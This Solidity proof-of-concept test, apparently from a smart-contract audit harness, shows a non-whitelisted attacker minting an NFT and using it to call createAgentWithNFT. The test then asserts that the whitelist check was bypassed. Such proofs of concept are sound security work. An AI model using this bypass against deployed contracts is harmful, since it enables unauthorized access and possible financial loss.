// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L12_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        MockERC721 nft = new MockERC721();
        uint256 tokenId = 1;
        address attacker = address(0xBEEF);

        nft.mint(attacker, tokenId);
        blueprint.setNFTContractAddress(address(nft));

        string memory proposal = "proposal";
        string memory url = "https://example.com";

        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithNFT.selector,
            projectId,
            proposal,
            address(0),
            url,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent was not created"
        );
    }
}
